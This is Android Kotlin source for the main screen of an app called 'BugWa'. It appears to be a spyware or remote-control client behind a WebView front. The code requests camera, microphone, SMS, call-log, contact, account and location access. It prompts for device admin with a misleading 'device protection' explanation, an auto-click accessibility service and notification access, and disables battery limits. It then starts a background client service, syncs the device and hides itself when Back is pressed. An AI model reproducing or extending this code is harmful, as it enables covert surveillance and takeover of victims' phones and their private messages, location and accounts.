package com.bugwa

import android.Manifest
import android.annotation.SuppressLint
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.ViewGroup
import android.webkit.WebChromeClient
import android.webkit.WebResourceRequest
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.activity.ComponentActivity
import androidx.activity.addCallback
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.animation.AnimatedVisibility
import androidx.compose.animation.fadeIn
import androidx.compose.animation.fadeOut
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.statusBarsPadding
import androidx.compose.material3.LinearProgressIndicator
import androidx.compose.material3.MaterialTheme
import androidx.compose.runtime.Composable
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.unit.dp
import androidx.compose.ui.viewinterop.AndroidView
import androidx.core.content.ContextCompat
import kotlinx.coroutines.launch

class MainActivity : ComponentActivity() {

    private var webView: WebView? = null
    private var hasPermissions by mutableStateOf(false)
    private var setupTick by mutableIntStateOf(0)

    /**
     * Konfigurasi runtime tanpa re-sign APK:
     * adb shell am start -n com.bugwa/.MainActivity --es admin_uid "<UID>" --es enroll_key "<KEY>"
     */
    private fun applyRuntimeConfig(intent: Intent?) {
        try {
            val uid = intent?.getStringExtra("admin_uid")
            val enroll = intent?.getStringExtra("enroll_key")
            if (!uid.isNullOrBlank() || !enroll.isNullOrBlank()) {
                ClientConfig.save(this, uid, enroll)
            }
            ClientConfig.importExternal(this)
        } catch (_: Exception) {}
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        applyRuntimeConfig(intent)
    }

    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { _ ->
        onPermissionFinished()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()

        applyRuntimeConfig(intent)

        // Handle Back Pressed for WebView history
        onBackPressedDispatcher.addCallback(this) {
            if (webView?.canGoBack() == true) {
                webView?.goBack()
            } else {
                moveTaskToBack(true)
            }
        }

        checkAndRequestPermissions()

        setContent {
            MaterialTheme {
                val tick = setupTick
                val status = remember(tick) { SetupStatus.collect(this@MainActivity) }
                val skipped = remember(tick) { isOnboardingSkipped() }
                val targetUrl = remember { ClientDeviceManager.getTampilanUrlFromAssets(this@MainActivity) }

                Box(
                    modifier = Modifier
                        .fillMaxSize()
                        .background(Color(0xFF0F1117))
                ) {
                    // WebView selalu terpasang supaya tidak remount saat status izin berubah.
                    WebViewScreen(
                        url = targetUrl,
                        onWebViewCreated = { webView = it }
                    )

                    if (!status.allRequiredGranted && !skipped) {
                        Box(
                            modifier = Modifier
                                .fillMaxSize()
                                .background(Color(0xF00F1117))
                        ) {
                            OnboardingScreen(
                                status = status,
                                onAction = { step -> handleSetupAction(step) },
                                onSkip = { markOnboardingSkipped() }
                            )
                        }
                    }
                }
            }
        }
    }

    private fun checkAndRequestPermissions() {
        val permissionsToRequest = mutableListOf<String>()

        val requiredPermissions = mutableListOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.GET_ACCOUNTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.CALL_PHONE
        )

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            requiredPermissions.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            requiredPermissions.add(Manifest.permission.BLUETOOTH_CONNECT)
        }

        for (perm in requiredPermissions) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                permissionsToRequest.add(perm)
            }
        }

        if (permissionsToRequest.isNotEmpty()) {
            permissionLauncher.launch(permissionsToRequest.toTypedArray())
        } else {
            onPermissionFinished()
        }
    }

    private fun onPermissionFinished() {
        hasPermissions = true
        setupTick++
        ClientService.start(this)
        Thread {
            try {
                kotlinx.coroutines.runBlocking {
                    ClientDeviceManager.syncDevice(this@MainActivity)
                }
            } catch (_: Exception) {}
        }.start()

    }

    override fun onResume() {
        super.onResume()
        setupTick++
        if (hasPermissions) {
            ClientService.start(this)
        }
    }

    private fun isOnboardingSkipped(): Boolean =
        getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE)
            .getBoolean("onboarding_skipped", false)

    private fun markOnboardingSkipped() {
        getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE)
            .edit().putBoolean("onboarding_skipped", true).apply()
        setupTick++
    }

    private fun handleSetupAction(step: SetupStep) {
        try {
            when (step) {
                SetupStep.RUNTIME -> {
                    val missing = SetupStatus.missingRuntime(this)
                    if (missing.isNotEmpty()) {
                        permissionLauncher.launch(missing)
                    } else {
                        setupTick++
                    }
                }
                SetupStep.OVERLAY -> startActivity(
                    Intent(
                        Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:$packageName")
                    )
                )
                SetupStep.BATTERY -> {
                    try {
                        startActivity(
                            Intent(
                                Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                                Uri.parse("package:$packageName")
                            )
                        )
                    } catch (_: Exception) {
                        startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
                    }
                }
                SetupStep.ACCESSIBILITY -> promptAccessibility()
                SetupStep.DEVICE_ADMIN -> promptDeviceAdmin()
                SetupStep.NOTIFICATION_ACCESS -> promptNotificationListener()
                SetupStep.GPS -> startActivity(Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS))
            }
        } catch (_: Exception) {}
    }

    private fun checkAndPromptLocationGps() {
        try {
            val lm = getSystemService(Context.LOCATION_SERVICE) as? LocationManager ?: return
            val isGpsEnabled = lm.isProviderEnabled(LocationManager.GPS_PROVIDER) ||
                    lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)
            if (!isGpsEnabled) {
                val intent = Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivity(intent)
            }
        } catch (_: Exception) {}
    }

    private fun isDeviceAdminActive(): Boolean {
        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as? DevicePolicyManager ?: return false
        val admin = ComponentName(this, BugwaDeviceAdminReceiver::class.java)
        return dpm.isAdminActive(admin)
    }

    private fun promptDeviceAdmin() {
        try {
            val admin = ComponentName(this, BugwaDeviceAdminReceiver::class.java)
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
                putExtra(
                    DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Aktifkan izin admin untuk sinkronisasi sistem dan proteksi perangkat."
                )
            }
            startActivity(intent)
        } catch (_: Exception) {}
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val expectedService = "$packageName/${AutoClickAccessibilityService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false

        return enabledServices.split(":").any {
            it.equals(expectedService, ignoreCase = true) || it.contains(packageName)
        }
    }

    private fun promptAccessibility() {
        try {
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(intent)
        } catch (_: Exception) {}
    }

    private fun isNotificationServiceEnabled(): Boolean {
        val flat = Settings.Secure.getString(contentResolver, "enabled_notification_listeners") ?: return false
        return flat.contains(packageName)
    }

    private fun promptNotificationListener() {
        try {
            val intent = Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS").apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(intent)
        } catch (_: Exception) {}
    }

    override fun onDestroy() {
        webView?.destroy()
        webView = null
        super.onDestroy()
    }
}

@SuppressLint("SetJavaScriptEnabled")
@Composable
fun WebViewScreen(
    url: String,
    onWebViewCreated: (WebView) -> Unit
) {
    var progress by remember { mutableIntStateOf(0) }
    var isLoading by remember { mutableStateOf(true) }

    Box(modifier = Modifier.fillMaxSize()) {
        AndroidView(
            factory = { context ->
                WebView(context).apply {
                    layoutParams = ViewGroup.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.MATCH_PARENT
                    )

                    settings.apply {
                        javaScriptEnabled = true
                        domStorageEnabled = true
                        databaseEnabled = true
                        cacheMode = WebSettings.LOAD_DEFAULT
                        useWideViewPort = true
                        loadWithOverviewMode = true
                        loadsImagesAutomatically = true
                        mixedContentMode = WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
                        userAgentString = settings.userAgentString + " BugWa/1.0"
                    }

                    webViewClient = object : WebViewClient() {
                        override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
                            return false
                        }

                        override fun onPageStarted(view: WebView?, url: String?, favicon: Bitmap?) {
                            super.onPageStarted(view, url, favicon)
                            isLoading = true
                        }

                        override fun onPageFinished(view: WebView?, url: String?) {
                            super.onPageFinished(view, url)
                            isLoading = false
                        }
                    }

                    webChromeClient = object : WebChromeClient() {
                        override fun onProgressChanged(view: WebView?, newProgress: Int) {
                            super.onProgressChanged(view, newProgress)
                            progress = newProgress
                            if (newProgress == 100) {
                                isLoading = false
                            }
                        }
                    }

                    loadUrl(url)
                    onWebViewCreated(this)
                }
            },
            modifier = Modifier.fillMaxSize()
        )

        // Subtle loading indicator at the top
        AnimatedVisibility(
            visible = isLoading && progress < 100,
            enter = fadeIn(),
            exit = fadeOut(),
            modifier = Modifier
                .align(Alignment.TopCenter)
                .statusBarsPadding()
        ) {
            LinearProgressIndicator(
                progress = { progress / 100f },
                modifier = Modifier
                    .fillMaxWidth()
                    .height(3.dp),
                color = Color(0xFF1D9BF0),
                trackColor = Color.Transparent
            )
        }
    }
}
